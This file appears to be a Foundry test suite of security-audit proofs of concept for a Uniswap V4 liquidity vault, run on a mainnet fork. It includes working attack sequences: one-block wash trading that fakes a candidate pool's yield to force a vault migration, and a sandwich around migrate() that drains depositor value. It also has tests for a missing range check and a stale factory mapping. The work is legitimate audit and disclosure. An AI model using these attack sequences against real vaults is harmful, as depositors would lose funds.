// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {PactolusVaultV7, PactolusVaultV7Module, PactolusVaultV7Base} from "../../src/PactolusVaultV7.sol";
import {PactolusFactoryV7} from "../../src/PactolusFactoryV7.sol";
import {PactolusMathV7} from "../../src/PactolusMathV7.sol";
import {TickMath} from "../../src/lib/TickMath.sol";
import {PoolKey, IPoolManager, IStateView} from "../../src/interfaces/IUniswapV4.sol";
import {IPoolManagerInit} from "../PactolusVaultFork.t.sol";
import {Att} from "../PactolusVaultV3Fork.t.sol";

interface IERC20a {
    function approve(address, uint256) external returns (bool);
    function balanceOf(address) external view returns (uint256);
}

/// Audit PoCs for V7 (pool switch / income / split). Mainnet fork of Elysium.
contract AuditV7Test is Test {
    IPoolManager constant PM = IPoolManager(0xE2e105d3F7209A9DA11f83cCf3E7398a753823F1);
    IStateView constant SV = IStateView(0x27eD73aE0652fdCf71d6793412A7525f32bE9dfE);
    address constant USDC = 0xb47c4C8F73F009CC0C0d3f92B388d13E293F0B65;
    address constant KNTQ = 0xe45a355d9e9cAd2aD85F2d03E3eE3102A036acF0;
    bytes32 constant HOOKED_ID = 0xc22f862224bc03d2f8c98ab0521571526b9ea5fc2203641faf2301ba9fadfd59;
    address constant TREASURY = 0x4e431A0b9be857419C26bD6fFFC9966b9cB7a639;

    PactolusFactoryV7 factory;
    PactolusVaultV7 impl;
    PactolusVaultV7Module moduleImpl;
    PactolusVaultV7 vault;
    PactolusVaultV7Module m;
    PoolKey key;   // vault's pool, 0.25%
    PoolKey keyC;  // attacker's candidate tier, 0.04% (fresh, attacker-initialised)
    Att trader;    // organic flow in the vault's pool
    Att atk;       // attacker in the candidate pool
    address owner = makeAddr("owner");
    address keeper = makeAddr("keeper");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    uint160 mkt;

    function setUp() public {
        vm.createSelectFork(vm.rpcUrl("elysium"));
        moduleImpl = new PactolusVaultV7Module();
        impl = new PactolusVaultV7(address(moduleImpl));
        PactolusMathV7 math = new PactolusMathV7();
        factory = new PactolusFactoryV7(PM, SV, address(impl), address(math), owner, keeper, TREASURY, 1000, 2500, type(uint256).max, 1 days);
        key = PoolKey(USDC, KNTQ, 2500, 50, address(0));
        keyC = PoolKey(USDC, KNTQ, 400, 8, address(0));
        (mkt,,,) = SV.getSlot0(HOOKED_ID);
        IPoolManagerInit(address(PM)).initialize(key, mkt);
        (uint160 c,,,) = SV.getSlot0(keccak256(abi.encode(keyC)));
        require(c == 0, "candidate tier already exists on mainnet");
        vm.prank(alice);
        vault = PactolusVaultV7(payable(factory.createVault(key, 1200)));
        m = PactolusVaultV7Module(address(vault));
        trader = new Att(PM, SV, key);
        atk = new Att(PM, SV, keyC);
        deal(USDC, address(trader), 10_000_000e6);
        deal(KNTQ, address(trader), 100_000_000e18);
        deal(USDC, address(atk), 10_000_000e6);
        deal(KNTQ, address(atk), 100_000_000e18);
        address[2] memory us = [alice, bob];
        for (uint256 i; i < 2; i++) {
            deal(USDC, us[i], 100_000e6);
            deal(KNTQ, us[i], 1_000_000e18);
            vm.startPrank(us[i]);
            IERC20a(USDC).approve(address(vault), type(uint256).max);
            IERC20a(KNTQ).approve(address(vault), type(uint256).max);
            vm.stopPrank();
        }
        vm.prank(alice);
        vault.deposit(5_000e6, 30_000e18, 0, alice);
        (uint256 t0, uint256 t1) = vault.getTotalAmounts();
        vm.prank(bob);
        vault.deposit(t0, t1, 0, bob);
    }

    // ------------------------------------------------------------------ helpers
    function _value(uint256 a0, uint256 a1) internal view returns (uint256) {
        return a0 + a1 * (uint256(1) << 96) / mkt * (uint256(1) << 96) / mkt; // in USDC (6dp) at the market price
    }

    function _vaultValue() internal view returns (uint256) {
        (uint256 t0, uint256 t1) = vault.getTotalAmounts();
        return _value(t0, t1);
    }

    function _atkValue() internal view returns (uint256) {
        return _value(IERC20a(USDC).balanceOf(address(atk)), IERC20a(KNTQ).balanceOf(address(atk)));
    }

    function _churn(uint256 rounds, uint256 bps) internal {
        (uint160 p,,,) = SV.getSlot0(keccak256(abi.encode(key)));
        for (uint256 i; i < rounds; i++) {
            trader.swapTo(uint160(uint256(p) * (10_000 + bps) / 10_000));
            trader.swapTo(uint160(uint256(p) * (10_000 - bps) / 10_000));
        }
        trader.swapTo(p);
    }

    function _follow(uint256 maxSteps) internal {
        for (uint256 i; i < maxSteps; i++) {
            vm.warp(vm.getBlockTimestamp() + 2 minutes + 1);
            (uint160 pool,) = vault.sqrtPrice();
            uint160 ref = vault.refSqrtPriceX96();
            uint160 next;
            if (pool >= ref) next = uint160(uint256(ref) * 10_024 / 10_000) < pool ? uint160(uint256(ref) * 10_024 / 10_000) : pool;
            else next = uint160(uint256(ref) * 9_976 / 10_000) > pool ? uint160(uint256(ref) * 9_976 / 10_000) : pool;
            vm.prank(keeper);
            vault.postReferencePrice(next);
            if (next == pool) return;
        }
    }

    function _floor(int24 t, int24 ts) internal pure returns (int24 c) {
        c = t / ts * ts;
        if (t < 0 && c != t) c -= ts;
    }

    /// Three honest days in the vault's pool with a trial on the attacker's tier running.
    function _trialWithOrganicFlow() internal {
        IPoolManagerInit(address(PM)).initialize(keyC, mkt); // anyone can open any hookless fee tier
        vm.prank(keeper);
        m.startTrial(400, 8);
        for (uint256 d; d < 3; d++) {
            _churn(5, 30); // real flow: the vault's current pool earns fees
            vm.warp(vm.getBlockTimestamp() + 1 days);
            _follow(1);
        }
        vm.warp(vm.getBlockTimestamp() + 1 hours);
        _follow(1);
    }

    /// In ONE block at the end of the trial: the attacker is the only LP of the candidate (narrow range around
    /// `target`) and wash-trades against itself. Every fee it pays comes back to it as LP, so it is free.
    function _washCandidate(uint160 target) internal returns (int24 l, int24 u, uint128 la) {
        bytes32 idC = keccak256(abi.encode(keyC));
        // move the empty candidate to `target`: no liquidity in the way, costs nothing
        atk.swapTo(target);
        (, int24 t,,) = SV.getSlot0(idC);
        l = _floor(t, 8) - 80;
        u = _floor(t, 8) + 80;
        la = uint128(uint256(vault.positionLiquidity()) * 2); // same order as the vault: dilution is ~1/3 only
        atk.liq(l, u, int256(uint256(la)));
        uint256 i;
        (uint256 cur, uint256 cand) = m.trialYields();
        console2.log("before wash: cur / cand", cur, cand);
        while ((cand == 0 || cand < cur * 13_000 / 10_000) && i < 400) {
            atk.swapTo(uint160(uint256(target) * 10_030 / 10_000));
            atk.swapTo(uint160(uint256(target) * 9_970 / 10_000));
            atk.swapTo(target);
            (cur, cand) = m.trialYields();
            i++;
        }
        console2.log("wash round trips:", i);
        console2.log("after wash:  cur / cand", cur, cand);
    }

    // =================================================================================================
    // F1: the pool-switch test is free to fake (one-block wash trading by a self-LP in the candidate);
    //     the keeper (or anyone, against an auto-migrating keeper bot) decides WHERE the vault goes.
    // =================================================================================================
    function poc_F1_washTradingForcesMigrationForFree() public {
        _trialWithOrganicFlow();
        uint256 atk0 = _atkValue();
        (uint160 refP) = vault.refSqrtPriceX96();
        (int24 l, int24 u, uint128 la) = _washCandidate(refP);

        vm.prank(keeper);
        m.migrate();
        assertEq(vault.poolId(), keccak256(abi.encode(keyC)), "vault moved to the attacker's 0.04% tier");

        // attacker leaves: the vault is now (almost) the only LP of a pool with no real flow
        atk.liq(l, u, -int256(uint256(la)));
        uint256 atk1 = _atkValue();
        console2.log("attacker value before / after (USDC 6dp):", atk0, atk1);
        // cost of the whole manipulation: only rounding (fees came back to the attacker as LP)
        assertApproxEqRel(atk1, atk0, 0.0001e18, "wash trading cost ~nothing");
        assertEq(SV.getLiquidity(keccak256(abi.encode(keyC))), vault.positionLiquidity(),
            "only the vault's base is active in the new pool");
    }

    // =================================================================================================
    // F2: sandwiching migrate(). The candidate is empty except for the attacker, so the attacker can park
    //     its price at the edge of the reference band for free BEFORE the vault's liquidity arrives, then
    //     trade it back to market against the vault's freshly placed liquidity.
    // =================================================================================================
    function poc_F2_migrateSandwichExtractsValue() public {
        _trialWithOrganicFlow();
        uint160 refP = vault.refSqrtPriceX96();
        uint160 low = uint160(uint256(refP) * 9_930 / 10_000); // price -1.4%: inside the 1.5% band
        uint256 atk0 = _atkValue();
        uint256 v0 = _vaultValue();
        (int24 l, int24 u, uint128 la) = _washCandidate(low);

        vm.prank(keeper);
        m.migrate(); // passes _checkReference: candidate is 1.4% off, inside the band
        console2.log("vault value right after migrate:", _vaultValue(), "before:", v0);

        // back-run: remove own liquidity, trade the candidate back to the market price against the vault
        atk.liq(l, u, -int256(uint256(la)));
        atk.swapTo(refP);
        uint256 v1 = _vaultValue();
        uint256 atk1 = _atkValue();
        console2.log("vault value before / after (USDC 6dp):", v0, v1);
        console2.log("attacker value before / after (USDC 6dp):", atk0, atk1);
        console2.log("vault loss bps:", (v0 - v1) * 10_000 / v0);
        assertGt(atk1, atk0, "attacker profits");
        assertLt(v1, v0, "depositors lose");
    }

    // =================================================================================================
    // F3: migrate() does not check that the new pool's tick is inside the re-centred base (rebalance() does).
    //     With the anchor lagging the market, the whole base is placed out of range in the new pool.
    // =================================================================================================
    function poc_F3_migratePlacesBaseOutOfRange() public {
        IPoolManagerInit(address(PM)).initialize(keyC, mkt);
        vm.prank(keeper);
        m.startTrial(400, 8);
        for (uint256 d; d < 3; d++) { _churn(2, 20); vm.warp(vm.getBlockTimestamp() + 1 days); _follow(1); }
        // last hour of the trial: an honest +8% market move; ref follows (0.24%/2min), anchor lags (5%/day)
        uint160 target = uint160(uint256(mkt) * 10_400 / 10_000);
        for (uint256 k; k < 60; k++) {
            (uint160 p,) = vault.sqrtPrice();
            uint160 nxt = uint160(uint256(p) * 10_024 / 10_000);
            if (nxt > target) nxt = target;
            trader.swapTo(nxt);
            _follow(1);
            if (nxt == target && vault.refSqrtPriceX96() == target) break;
        }
        (int24 l, int24 u, uint128 la) = _washCandidate(target); // candidate at the market price too
        vm.prank(keeper);
        vm.expectRevert(PactolusVaultV7Base.BadRange.selector);
        vault.rebalance(); // rebalance refuses a base that would not contain the price
        vm.prank(keeper);
        m.migrate();       // migrate does not check
        (, int24 tick) = vault.sqrtPrice();
        console2.log("tick / lower / upper:");
        console2.logInt(tick);
        console2.logInt(vault.lower());
        console2.logInt(vault.upper());
        atk.liq(l, u, -int256(uint256(la)));
        assertTrue(tick < vault.lower() || tick >= vault.upper(), "base placed out of range");
    }

    // =================================================================================================
    // F4: factory.vaultFor is not updated on migrate.
    // =================================================================================================
    function poc_F4_vaultForStaleAfterMigrate() public {
        _trialWithOrganicFlow();
        (int24 l, int24 u, uint128 la) = _washCandidate(vault.refSqrtPriceX96());
        vm.prank(keeper);
        m.migrate();
        atk.liq(l, u, -int256(uint256(la)));
        bytes32 oldId = keccak256(abi.encode(key));
        assertEq(factory.vaultFor(oldId, 1200), address(vault), "still listed for the pool it left");
        assertEq(factory.vaultFor(vault.poolId(), 1200), address(0), "not listed for the pool it is in");
        vm.prank(bob);
        vm.expectRevert(PactolusFactoryV7.Exists.selector);
        factory.createVault(key, 1200); // nobody but the owner can open a vault on the (now empty) slot
    }

    // =================================================================================================
    // Sanity: the split cannot be bypassed (module / implementation called directly are inert).
    // =================================================================================================
    function test_S1_moduleAndImplInert() public {
        PactolusVaultV7Base.Init memory p;
        vm.expectRevert(PactolusVaultV7Base.BadConfig.selector);
        impl.initialize(p);
        vm.expectRevert(PactolusVaultV7Base.Locked.selector);
        moduleImpl.claimIncome(alice, 0, 0);
        vm.expectRevert(PactolusVaultV7Base.NotKeeper.selector);
        moduleImpl.migrate();
        vm.expectRevert(PactolusVaultV7Base.NotOwner.selector);
        moduleImpl.setPaused(true);
        vm.expectRevert(PactolusVaultV7Base.Locked.selector);
        impl.withdraw(1, 0, 0, alice);
        // module storage untouched by vault use
        assertEq(moduleImpl.keeper(), address(0));
        assertEq(vault.module(), address(moduleImpl));
    }

    // Sanity: income claims never move value between holders, even with stale income records.
    function test_S2_incomeOnlyBurnsOwnShares() public {
        vm.prank(alice);
        m.setIncomeMode(true);
        _churn(20, 30);
        _follow(3);
        vault.compound();
        // alice moves all shares away and back in pieces; income record stays, value per share must not change
        uint256 a = vault.balanceOf(alice);
        vm.prank(alice);
        vault.transfer(alice, a); // self transfer: no double settle
        (uint256 e0, uint256 e1) = m.incomeOf(alice);
        uint256 spBefore = _vaultValue() * 1e18 / vault.totalSupply();
        uint256 bobBefore = vault.balanceOf(bob);
        vm.prank(keeper);
        m.payIncome(alice);
        uint256 spAfter = _vaultValue() * 1e18 / vault.totalSupply();
        assertApproxEqRel(spAfter, spBefore, 1e12, "share price unchanged");
        assertEq(vault.balanceOf(bob), bobBefore);
        assertGt(e0 + e1, 0);
    }
}
